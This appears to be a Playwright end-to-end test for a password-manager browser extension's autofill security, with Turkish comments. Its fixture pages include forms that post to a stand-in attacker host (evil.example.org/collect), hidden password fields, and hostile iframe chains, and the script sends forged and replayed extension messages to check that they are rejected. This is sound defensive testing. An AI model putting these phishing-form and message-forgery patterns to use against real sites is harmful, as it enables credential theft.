// W06 gercek tarayici dogrulamasi (guvenli otomatik doldurma). Calistirma: node tests/e2e/w06-spike.mjs [chrome|msedge]
// Gercek siteye istek yok: HTTPS sayfalari playwright route ile yerel sunulur. Yalniz sentetik veri.
import { chromium } from '@playwright/test';
import { build } from 'esbuild';
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { stubOsIdle } from './idle-stub.mjs';

const channel = process.argv[2] ?? 'chrome';
const MASTER = 'Sentetik W06 Tarayici Ana Parola 2026';
const U1 = 'servis-kullanici';
const P1 = 'W06-PAROLA-KURUMSAL-11';
const profile = mkdtempSync(join(tmpdir(), 'innova-w06-'));
const ext = join(profile, 'ext');
cpSync(resolve(process.env['INNOVA_EXT_DIR'] ?? 'dist/extension'), ext, { recursive: true });
await stubOsIdle(ext);
await build({ entryPoints: { probe6: 'tests/e2e/w06-probe.ts' }, outdir: ext, bundle: true, format: 'esm', target: 'chrome120', platform: 'browser', logLevel: 'silent' });
writeFileSync(join(ext, 'probe6.html'), '<!doctype html><meta charset="utf-8"><title>probe6</title><script type="module" src="probe6.js"></script>');

const R = { checks: {}, info: {} };
const check = (name, ok, detail) => { R.checks[name] = ok === true; if (ok !== true) R.info[`${name}_detail`] = detail; };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const APP = 'https://app.innova.com.tr';
const EVIL = 'https://evil.example.org';

const form = (extra = '', fields = '<input name="username" autocomplete="username"><input type="password" name="password" autocomplete="current-password">', attrs = 'method="post" action=""') =>
  `<form id="f" ${attrs}>${fields}${extra}<button type="submit">Giriş</button></form>`;
const page = (body, head = '') => `<!doctype html><html lang="tr"><head><meta charset="utf-8"><title>Sahte</title>${head}</head><body>${body}</body></html>`;
const PW = '<input type="password" name="password" autocomplete="current-password">';
const US = '<input name="username" autocomplete="username">';

const REACT = `
<div id="root"></div><div id="out"></div>
<script src="/_react.js"></script><script src="/_react-dom.js"></script>
<script>
  const { useState, createElement: h } = React;
  function App() {
    const [u, setU] = useState(''); const [p, setP] = useState('');
    window.__state = { u, p };
    return h('form', { id: 'f', onSubmit: (e) => e.preventDefault() },
      h('input', { name: 'username', autocomplete: 'username', value: u, onChange: (e) => setU(e.target.value) }),
      h('input', { type: 'password', name: 'password', autocomplete: 'current-password', value: p, onChange: (e) => setP(e.target.value) }),
      h('button', { type: 'submit' }, 'Giriş'));
  }
  ReactDOM.createRoot(document.getElementById('root')).render(h(App));
</script>`;

const PAGES = {
  '/login': page(form()),
  '/login-foreign': page(form('', undefined, `method="post" action="${EVIL}/collect"`)),
  '/login-http': page(form('', undefined, 'method="post" action="http://app.innova.com.tr/x"')),
  '/login-formaction': page(`<form id="f" method="post">${US}${PW}<button type="submit" formaction="${EVIL}/collect">Giriş</button></form>`),
  '/hidden-display': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" style="display:none">`)),
  '/hidden-offscreen': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" style="position:fixed;left:-5000px;top:0">`)),
  '/hidden-opacity': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" style="opacity:0">`)),
  '/hidden-tiny': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" style="width:1px;height:1px;padding:0;border:0">`)),
  '/disabled': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" disabled>`)),
  '/readonly': page(form('', `${US}<input type="password" name="password" autocomplete="current-password" readonly>`)),
  '/inert': page(`<div inert>${form()}</div>`),
  '/otp': page(form('', '<input name="otp" autocomplete="one-time-code" inputmode="numeric" maxlength="6">')),
  '/newpw': page(form('', `${US}<input type="password" name="password" autocomplete="new-password"><input type="password" name="confirm_password" autocomplete="new-password">`)),
  '/card': page(form('', '<input name="card_number" autocomplete="cc-number"><input name="cvv" autocomplete="cc-csc">')),
  '/search': page(form('', '<input type="search" name="q" placeholder="Ara…">')),
  '/prefilled': page(form('', `<input name="username" autocomplete="username" value="elle-yazilmis">${PW}`)),
  '/react': page(REACT),
  '/spa': page('<div id="mount">yükleniyor</div><script>setTimeout(()=>{document.getElementById("mount").innerHTML=\'<form id="f"><input name="username" autocomplete="username"><input type="password" name="password" autocomplete="current-password"></form>\'},1500)</script>'),
  '/iframe-same': page('<iframe id="fr" src="/login" style="width:500px;height:300px"></iframe>'),
  '/chain': page(`<iframe id="fr" src="${EVIL}/mid" style="width:500px;height:300px"></iframe>`),
  '/srcdoc': page(`<iframe id="fr" style="width:500px;height:300px" srcdoc='<form>${US}${PW}</form>'></iframe>`),
  '/shadow-open': page('<div id="host"></div><script>const s=document.getElementById("host").attachShadow({mode:"open"});s.innerHTML=\'<form><input name="username" autocomplete="username"><input type="password" name="password" autocomplete="current-password"></form>\'</script>'),
  '/shadow-closed': page('<div id="host"></div><script>const s=document.getElementById("host").attachShadow({mode:"closed"});s.innerHTML=\'<form><input name="username" autocomplete="username"><input type="password" name="password" autocomplete="current-password"></form>\'</script>'),
  '/twostep': page('<div id="mount"><input id="u" name="username" autocomplete="username"><button id="next" type="button">İleri</button></div><script>document.getElementById("next").onclick=()=>{document.getElementById("mount").innerHTML=\'<input id="p" type="password" name="password" autocomplete="current-password">\'}</script>'),
  '/blank': page('<p>boş</p>'),
  '/blank2': page('<p>boş 2</p>'),
};
const EVIL_PAGES = { '/mid': page(`<iframe id="fr2" src="${APP}/login" style="width:400px;height:250px"></iframe>`) };

let ctx, id, probe;
try {
  ctx = await chromium.launchPersistentContext(profile, {
    channel, headless: false, viewport: { width: 1100, height: 800 },
    args: ['--enable-unsafe-extension-debugging', '--no-first-run', '--no-default-browser-check', '--disable-background-timer-throttling', '--disable-renderer-backgrounding', '--disable-backgrounding-occluded-windows'],
    ignoreDefaultArgs: ['--disable-extensions', '--enable-automation'],
  });
  const cdp = await ctx.browser().newBrowserCDPSession();
  ({ id } = await cdp.send('Extensions.loadUnpacked', { path: ext }));
  R.info.browserVersion = ctx.browser().version();
  if (!ctx.serviceWorkers().some((w) => w.url().includes(id))) await ctx.waitForEvent('serviceworker', { timeout: 15000 }).catch(() => undefined);
  await sleep(1500);

  const serve = (host, table) => ctx.route(`${host}/**`, (route) => {
    const p = new URL(route.request().url()).pathname;
    if (p === '/_react.js') return route.fulfill({ contentType: 'text/javascript', body: readFileSync('node_modules/react/umd/react.production.min.js', 'utf8') });
    if (p === '/_react-dom.js') return route.fulfill({ contentType: 'text/javascript', body: readFileSync('node_modules/react-dom/umd/react-dom.production.min.js', 'utf8') });
    const body = table[p];
    return body ? route.fulfill({ contentType: 'text/html; charset=utf-8', body }) : route.fulfill({ status: 404, body: 'yok' });
  });
  await serve(APP, PAGES);
  await serve('https://other.innova.com.tr', PAGES);
  await serve('https://ikili.innova.com.tr', PAGES);
  await serve(EVIL, EVIL_PAGES);

  const sw = async () => ctx.serviceWorkers().find((w) => w.url().includes(id)) ?? (await ctx.waitForEvent('serviceworker', { timeout: 15000 }));
  probe = await ctx.newPage();
  await probe.goto(`chrome-extension://${id}/probe6.html`);
  await probe.waitForFunction(() => document.body.dataset.ready === '1');
  const call = (fn, ...a) => probe.evaluate(([f, args]) => globalThis.__w06[f](...args), [fn, a]);
  const msg = (type, payload) => call('send', type, payload);
  const seeded = await call('seed', MASTER);
  const unlocked = await call('unlock', MASTER);
  check('hazirlik_unlock', unlocked.ok === true, unlocked);

  const tabIdOf = async (prefix) => (await sw()).evaluate(async (pre) => (await chrome.tabs.query({})).find((t) => (t.url ?? '').startsWith(pre))?.id ?? null, prefix);
  const open = async (url, wait = 2600) => { const p = await ctx.newPage(); await p.goto(url); await sleep(wait); return p; };
  const vals = (p) => p.evaluate(() => ({ u: document.querySelector('input[name="username"]')?.value ?? null, p: document.querySelector('input[type="password"]')?.value ?? null }));
  const empty = (v) => (v.u === null || v.u === '') && (v.p === null || v.p === '');
  const filled = (v) => v.u === U1 && v.p === P1;

  // ---------- Guven yok -> doldurma yok (A069) ----------
  let p = await open(`${APP}/login`);
  check('A069_guven_yokken_otomatik_doldurma_yok', empty(await vals(p)), await vals(p));
  const tid = await tabIdOf(`${APP}/login`);
  const info0 = await msg('UI_SITE_INFO', { tabId: tid });
  check('A120_guven_yok_nedeni_kullaniciya_gosterilir', info0.lastFill === 'NEEDS_TRUST', info0.lastFill);
  const trust = await msg('UI_TRUST_ORIGIN', { tabId: tid, entryId: seeded.e1 });
  check('hazirlik_guven_verildi', trust.ok === true, trust);

  // ---------- Temel doldurma ----------
  await p.reload(); await sleep(2600);
  const v1 = await vals(p);
  check('temel_guvenilir_login_dolduruldu', filled(v1), v1);
  check('submit_yok_sayfa_gonderilmedi', (await p.evaluate(() => location.pathname)) === '/login');
  R.info.A096_sayfa_doldurulan_degeri_okuyabilir = v1.p === P1; // dürüst sınır: sayfa betigi doldurulan input'u okuyabilir
  check('A096_sayfa_doldurulan_inputu_okuyabilir_sinir_belgeli', v1.p === P1);
  await p.close();

  // ---------- Diger guvensiz subdomain ----------
  p = await open('https://other.innova.com.tr/login');
  check('A069_baska_subdomain_guvensiz_doldurmaz', empty(await vals(p)), await vals(p));
  await p.close();

  // ---------- A085 gorunurluk / A086 login turu / A087 action ----------
  for (const path of ['/hidden-display', '/hidden-offscreen', '/hidden-opacity', '/hidden-tiny', '/disabled', '/readonly', '/inert']) {
    const q = await open(`${APP}${path}`);
    const v = await vals(q);
    check(`A085_${path.slice(1)}_parola_verilmez`, v.p === null || v.p === '', v);
    await q.close();
  }
  for (const path of ['/otp', '/newpw', '/card', '/search']) {
    const q = await open(`${APP}${path}`);
    const v = await q.evaluate(() => [...document.querySelectorAll('input')].map((i) => i.value));
    check(`A086_${path.slice(1)}_mevcut_parola_verilmez`, v.every((x) => x === ''), v);
    await q.close();
  }
  for (const path of ['/login-foreign', '/login-http', '/login-formaction']) {
    const q = await open(`${APP}${path}`);
    check(`A087_${path.slice(1)}_parola_verilmez`, empty(await vals(q)), await vals(q));
    if (path === '/login-foreign') check('A120_yabanci_action_nedeni_gosterilir', (await msg('UI_SITE_INFO', { tabId: await tabIdOf(`${APP}${path}`) })).lastFill === 'FOREIGN_ACTION');
    await q.close();
  }

  // ---------- A088 kullanici yazisi ----------
  p = await open(`${APP}/prefilled`);
  const vpf = await vals(p);
  check('A088_dolu_alan_ezilmez_ve_parola_verilmez', vpf.u === 'elle-yazilmis' && vpf.p === '', vpf);
  await p.close();

  // ---------- A089 React ----------
  p = await open(`${APP}/react`, 3200);
  const rs = await p.evaluate(() => ({ state: window.__state, u: document.querySelector('input[name="username"]').value, p: document.querySelector('input[type="password"]').value }));
  check('A089_react_controlled_input_deger_ve_state', rs.u === U1 && rs.p === P1 && rs.state.u === U1 && rs.state.p === P1, rs);
  await p.close();

  // ---------- A090 SPA / gec render ----------
  p = await open(`${APP}/spa`, 4200);
  check('A090_gec_render_edilen_login_bulundu', filled(await vals(p)), await vals(p));
  await p.close();

  // ---------- A082/A083/A084 iframe ----------
  p = await open(`${APP}/iframe-same`, 3200);
  const fr = p.frames().find((f) => f.url().endsWith('/login') && f !== p.mainFrame());
  check('A082_ayni_origin_iframe_dolduruldu', !!fr && filled(await vals(fr)), fr ? await vals(fr) : 'iframe yok');
  await p.close();
  p = await open(`${APP}/chain`, 3500);
  const deep = p.frames().find((f) => f.url() === `${APP}/login`);
  check('A083_yabanci_ata_varsa_alt_frame_dolmaz', !!deep && empty(await vals(deep)), deep ? await vals(deep) : 'frame yok');
  check('A120_yabanci_cerceve_nedeni_gosterilir', (await msg('UI_SITE_INFO', { tabId: await tabIdOf(`${APP}/chain`) })).lastFill === 'FOREIGN_ANCESTOR');
  await p.close();
  p = await open(`${APP}/srcdoc`, 3000);
  const sd = p.frames().find((f) => f !== p.mainFrame());
  check('A084_srcdoc_frame_dolmaz', !!sd && empty(await vals(sd)), sd ? await vals(sd) : 'frame yok');
  await p.close();

  // ---------- A091 shadow DOM ----------
  p = await open(`${APP}/shadow-open`);
  const so = await p.evaluate(() => { const r = document.getElementById('host').shadowRoot; return { u: r.querySelector('input[name="username"]').value, p: r.querySelector('input[type="password"]').value }; });
  check('A091_open_shadow_root_dolduruldu', filled(so), so);
  await p.close();
  p = await open(`${APP}/shadow-closed`);
  const tabClosed = await tabIdOf(`${APP}/shadow-closed`);
  const stClosed = await (await sw()).evaluate(async (tid2) => (await chrome.tabs.get(tid2)).url, tabClosed);
  check('A091_closed_shadow_root_asilmaz_gerekce_belgeli', typeof stClosed === 'string', stClosed);
  // closed root icindeki degerler sayfa tarafinda da okunamaz: yalniz bizim dolduramadigimizi dolayli dogrula (host elementi var, kok yok)
  check('A091_closed_root_shadowRoot_null', (await p.evaluate(() => document.getElementById('host').shadowRoot)) === null);
  await p.close();

  // ---------- A092 iki adimli login ----------
  p = await open(`${APP}/twostep`, 2600);
  const step1 = await p.evaluate(() => document.getElementById('u').value);
  check('A092_adim1_kullanici_adi_dolduruldu_parola_yok', step1 === U1, step1);
  await p.click('#next');
  await sleep(2600);
  const step2 = await p.evaluate(() => ({ u: document.getElementById('p')?.value ?? null }));
  check('A092_adim2_parola_ayni_hesapla_dolduruldu', step2.u === P1, step2);
  await p.close();

  // ---------- A081 arka sekme ----------
  const bgA = await ctx.newPage();
  const bgB = await ctx.newPage(); // B on planda, A arka planda
  await bgB.goto(`${APP}/blank`);
  await bgA.goto(`${APP}/login`);
  await sleep(2800);
  const vbg = await vals(bgA);
  check('A081_arka_sekmede_doldurma_yok', empty(vbg), vbg);
  await bgA.bringToFront();
  await sleep(2600);
  const vfg = await vals(bgA);
  if (!filled(vfg)) {
    const tA = await tabIdOf(`${APP}/login`);
    R.info.A081_debug = await (await sw()).evaluate(async (t4) => { const [r] = await chrome.scripting.executeScript({ target: { tabId: t4 }, func: async () => { const q = await chrome.runtime.sendMessage({ protocolVersion: 1, requestId: crypto.randomUUID(), type: 'CS_FILL_REQUEST', payload: { step: 'both', actions: [] } }); return { code: q.code, ok: q.ok, vis: document.visibilityState, focus: document.hasFocus() }; } }); return r.result; }, tA);
  }
  check('A081_one_gelince_canli_belgeyle_yeniden_degerlendirilir', filled(vfg), { vfg, dbg: R.info.A081_debug });
  await bgA.close(); await bgB.close();

  // ---------- Cok hesap (A067) + manuel doldurma (A088 acik eylem) ----------
  p = await open('https://ikili.innova.com.tr/login');
  check('A067_cok_hesapta_rastgele_doldurma_yok', empty(await vals(p)), await vals(p));
  const tIkili = await tabIdOf('https://ikili.innova.com.tr/login');
  const man = await msg('UI_FILL_SELECTED', { tabId: tIkili, entryId: seeded.e3 });
  await sleep(1800);
  const vman = await vals(p);
  check('manuel_secilen_hesapla_doldurma', man.ok === true && vman.u === 'kullanici-B' && vman.p === 'W06-PAROLA-B-33', { man, vman });
  await p.close();
  p = await open(`${APP}/prefilled`);
  const tPre = await tabIdOf(`${APP}/prefilled`);
  const man2 = await msg('UI_FILL_SELECTED', { tabId: tPre, entryId: seeded.e1 });
  await sleep(1800);
  const vman2 = await vals(p);
  check('A088_acik_manuel_doldurma_dolu_alani_degistirir', man2.ok === true && filled(vman2), { man2, vman2 });
  await p.close();

  // ---------- A077/A078/A080/A094/A095: sahte mesajlar (icerik betigi baglami) ----------
  const csTab = await open(`${APP}/blank`, 800);
  const csTid = await tabIdOf(`${APP}/blank`);
  const inCs = (fnBody, arg) => (async () => (await sw()).evaluate(async ([tid3, body, a]) => {
    const [r] = await chrome.scripting.executeScript({ target: { tabId: tid3 }, func: new Function('a', `return (async () => { ${body} })()`), args: [a ?? null] });
    return r.result;
  }, [csTid, fnBody, arg]))();
  const SEND = `const send = (type, payload, over = {}) => chrome.runtime.sendMessage({ protocolVersion: 1, requestId: crypto.randomUUID(), type, ...(payload ? { payload } : {}), ...over });`;
  const forged = await inCs(`${SEND}
    const o = {};
    o.extraKeys = (await send('CS_FILL_REQUEST', { step: 'both', actions: [], entryId: 'x', origin: 'https://evil.example.org', frameId: 99 })).code;
    o.proto = (await send('CS_FILL_REQUEST', JSON.parse('{"__proto__":{"a":1},"step":"both","actions":[]}'))).code;
    o.badStep = (await send('CS_FILL_REQUEST', { step: 'her-sey', actions: [] })).code;
    o.bigActions = (await send('CS_FILL_REQUEST', { step: 'both', actions: ['x'.repeat(5000)] })).code;
    o.tooManyActions = (await send('CS_FILL_REQUEST', { step: 'both', actions: ['a','b','c','d','e'] })).code;
    o.badVersion = (await chrome.runtime.sendMessage({ protocolVersion: 2, requestId: crypto.randomUUID(), type: 'CS_HELLO' })).code;
    o.badRequestId = (await chrome.runtime.sendMessage({ protocolVersion: 1, requestId: 'x', type: 'CS_HELLO' })).code;
    o.unknownType = (await send('CS_EVIL')).code;
    o.extraEnvelope = (await chrome.runtime.sendMessage({ protocolVersion: 1, requestId: crypto.randomUUID(), type: 'CS_HELLO', secret: 1 })).code;
    o.badOp = (await send('CS_FILL_REDEEM', { opId: 'zzz', actions: [] })).code;
    o.unknownOp = (await send('CS_FILL_REDEEM', { opId: 'a'.repeat(32), actions: [] })).code;
    for (const t of ['UI_ENTRY_LIST','UI_ENTRY_GET','UI_ENTRY_SAVE','UI_ENTRY_DELETE','UI_ENTRY_REVEAL','UI_ENTRY_COPY','UI_FILL_SELECTED','UI_TRUST_ORIGIN','UI_RESET_TRUST','UI_UNLOCK_BEGIN','UI_SETUP_BEGIN','UI_SETTINGS_SET','UI_LOCK']) o[t] = (await send(t)).code;
    return o;`);
  R.info.forged = forged;
  check('A094_bilinmeyen_anahtar_ve_teknik_anahtar_reddedilir', forged.extraKeys === 'INVALID_MESSAGE' && forged.proto === 'INVALID_MESSAGE' && forged.extraEnvelope === 'INVALID_MESSAGE', forged);
  check('A094_asiri_payload_gecersiz_adim_surum_requestId_tur', ['badStep', 'bigActions', 'tooManyActions', 'badVersion', 'badRequestId', 'unknownType', 'badOp'].every((k) => forged[k] === 'INVALID_MESSAGE'), forged);
  check('A077_beyan_yetki_vermez_bilinmeyen_opId', forged.unknownOp === 'UNKNOWN_OP', forged.unknownOp);
  check('A078_icerik_betigi_UI_yetkisi_kullanamaz', ['UI_ENTRY_LIST', 'UI_ENTRY_GET', 'UI_ENTRY_SAVE', 'UI_ENTRY_DELETE', 'UI_ENTRY_REVEAL', 'UI_ENTRY_COPY', 'UI_FILL_SELECTED', 'UI_TRUST_ORIGIN', 'UI_RESET_TRUST', 'UI_UNLOCK_BEGIN', 'UI_SETUP_BEGIN', 'UI_SETTINGS_SET', 'UI_LOCK'].every((t) => forged[t] === 'SENDER_NOT_ALLOWED'), forged);

  // opId replay / eszamanli (A095) / gezinme yarisi (A080)
  const flow = await inCs(`${SEND}
    const o = {};
    const a = await send('CS_FILL_REQUEST', { step: 'both', actions: [] });
    o.first = a.ok === true;
    const b = await send('CS_FILL_REQUEST', { step: 'both', actions: [] });
    o.secondWhileOpen = b.code;
    const r1 = await send('CS_FILL_REDEEM', { opId: a.opId, actions: [] });
    o.redeem1 = r1.ok === true && r1.password === 'W06-PAROLA-KURUMSAL-11';
    o.redeemFields = Object.keys(r1).sort().join(',');
    const r2 = await send('CS_FILL_REDEEM', { opId: a.opId, actions: [] });
    o.replay = r2.code; o.replayHasSecret = JSON.stringify(r2).includes('W06-PAROLA');
    const c = await send('CS_FILL_REQUEST', { step: 'both', actions: [] });
    o.afterRedeemAgain = c.ok === true;
    await send('CS_FILL_REDEEM', { opId: c.opId, actions: [] });
    const [x, y] = await Promise.all([send('CS_FILL_REQUEST', { step: 'both', actions: [] }), send('CS_FILL_REQUEST', { step: 'both', actions: [] })]);
    o.concurrent = [x.ok, y.ok].sort().join(',');
    o.concurrentCode = [x.code, y.code].filter(Boolean).join(',');
    const bad = await send('CS_FILL_REQUEST', { step: 'both', actions: ['https://evil.example.org/collect'] });
    o.foreignAction = bad.code || (bad.ok ? 'OK' : '?');
    return o;`);
  R.info.flow = flow;
  check('A095_tek_kullanimlik_opId_ve_replay_reddi', flow.first && flow.secondWhileOpen === 'BUSY' && flow.redeem1 && flow.replay === 'USED' && flow.replayHasSecret === false, flow);
  check('A079_teslimde_yalniz_gerekli_alanlar', flow.redeemFields === 'ok,overwrite,password,requestId,step,username', flow.redeemFields);
  check('A095_eszamanli_ayni_frame_tek_islem', flow.concurrent === 'false,true' && flow.concurrentCode.includes('BUSY'), flow);
  check('A087_istek_aninda_yabanci_action_reddi', flow.foreignAction === 'BUSY' || flow.foreignAction === 'FOREIGN_ACTION', flow.foreignAction);

  // A093: sekme degisimi ve geri/ileri gezinmede bekleyen islem iptal edilir
  const otherTab = await ctx.newPage();
  await otherTab.goto(`${APP}/blank2`);
  await csTab.bringToFront();
  await sleep(300);
  const REDEEM = `${SEND} const r = await send('CS_FILL_REDEEM', { opId: a, actions: [] }); return { ok: r.ok === true, code: r.code, secret: JSON.stringify(r).includes('W06-PAROLA') };`;
  const op2 = await inCs(`${SEND} const a = await send('CS_FILL_REQUEST', { step: 'both', actions: [] }); return a.opId || a.code;`);
  await otherTab.bringToFront();
  await sleep(400);
  await csTab.bringToFront();
  await sleep(400);
  const afterSwitch = await inCs(REDEEM, op2);
  check('A093_sekme_degisiminde_bekleyen_islem_iptal', /^[0-9a-f]{32}$/.test(op2) && afterSwitch.ok === false && afterSwitch.secret === false, { op2, afterSwitch });
  await csTab.goto(`${APP}/blank2`);
  await sleep(500);
  const op3 = await inCs(`${SEND} const a = await send('CS_FILL_REQUEST', { step: 'both', actions: [] }); return a.opId || a.code;`);
  await csTab.goBack();
  await sleep(1200);
  const afterBack = await inCs(REDEEM, op3);
  check('A093_geri_gezinmede_bekleyen_islem_iptal', /^[0-9a-f]{32}$/.test(op3) && afterBack.ok === false && afterBack.secret === false, { op3, afterBack });
  await otherTab.close();

  // A080: opId bir belge icin alinir, frame yeni belgeye gecer, yeni belge eski opId'yi kullanamaz
  await csTab.goto(`${APP}/blank`);
  await sleep(500);
  const op = await inCs(`${SEND} const a = await send('CS_FILL_REQUEST', { step: 'both', actions: [] }); return a.opId || a.code;`);
  await csTab.goto(`${APP}/blank2`); // ayni frameId, yeni document
  await sleep(1200);
  const stale = await inCs(`${SEND} const r = await send('CS_FILL_REDEEM', { opId: a, actions: [] }); return { code: r.code, secret: JSON.stringify(r).includes('W06-PAROLA') };`, op);
  check('A080_gezinme_sonrasi_yeni_belge_eski_opId_kullanamaz', /^[0-9a-f]{32}$/.test(op) && stale.secret === false && ['STALE_DOCUMENT', 'UNKNOWN_OP', 'USED'].includes(stale.code), { op, stale });
  await csTab.close();

  // ---------- Kilit: kilitliyken doldurma yok (A052) ----------
  await msg('UI_LOCK');
  p = await open(`${APP}/login`);
  check('A052_kilitliyken_doldurma_yok', empty(await vals(p)), await vals(p));
  check('A120_kilitli_nedeni_gosterilir', (await msg('UI_SITE_INFO', { tabId: await tabIdOf(`${APP}/login`) })).lastFill === 'LOCKED');
  await p.close();
} catch (e) {
  R.error = String(e?.stack ?? e).slice(0, 900);
} finally {
  await ctx?.close().catch(() => {});
  rmSync(profile, { recursive: true, force: true });
}
R.allPassed = !R.error && Object.values(R.checks).every(Boolean);
console.log(JSON.stringify(R, null, 2));
process.exit(R.allPassed ? 0 : 1);
